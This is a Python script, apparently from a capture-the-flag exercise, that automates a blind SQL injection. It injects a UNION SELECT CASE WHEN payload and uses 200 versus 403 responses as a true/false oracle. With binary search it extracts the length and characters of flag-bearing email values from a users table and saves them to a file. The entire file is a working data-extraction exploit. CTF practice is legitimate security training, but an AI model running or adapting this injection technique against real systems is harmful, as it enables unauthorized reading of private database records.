import sys,time
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
def oracle(cond):
    for attempt in range(4):
        st,b=S.raw_probe("' UNION SELECT CASE WHEN (%s) THEN 'mykey42' ELSE 'zzz' END -- " % cond)
        if st in (200,403):
            time.sleep(0.55)
            return st==200
        time.sleep(3)
    raise SystemExit("oracle fail")
def intval(expr, lo=0, hi=100):
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
def charat(expr, i):
    a,b=32,126
    while a<b:
        mid=(a+b)//2
        if oracle(f"unicode(substr(({expr}),{i},1))>{mid}"): a=mid+1
        else: b=mid
    return chr(a)
PREFIX="BYPASS_CTF{"
E1="SELECT email FROM users WHERE email LIKE '%BYPASS_CTF{%' LIMIT 1"
print("prefix ok?", oracle(f"substr(({E1}),1,11)='{PREFIX}'"), flush=True)
L1=intval(f"length(({E1}))",0,100)
print("L1",L1,flush=True)
mid1=""
for i in range(12,L1):
    mid1+=charat(E1,i); print("mid1",repr(mid1),flush=True)
suf1=charat(E1,L1); print("suf1",repr(suf1),flush=True)
em1=PREFIX+mid1+suf1
print("EMAIL1",repr(em1),flush=True)
q=em1.replace("'","''")
E2=f"SELECT email FROM users WHERE email LIKE '%BYPASS_CTF{{%' AND email <> '{q}' LIMIT 1"
print("prefix2 ok?", oracle(f"substr(({E2}),1,11)='{PREFIX}'"), flush=True)
L2=intval(f"length(({E2}))",0,100)
print("L2",L2,flush=True)
mid2=""
for i in range(12,L2):
    mid2+=charat(E2,i); print("mid2",repr(mid2),flush=True)
suf2=charat(E2,L2); print("suf2",repr(suf2),flush=True)
em2=PREFIX+mid2+suf2
print("EMAIL2",repr(em2),flush=True)
open('/home/thinh/ctf/bypassctf/scratch/72/flag_emails.txt','w').write(em1+"\n"+em2+"\n")
print("DONE")
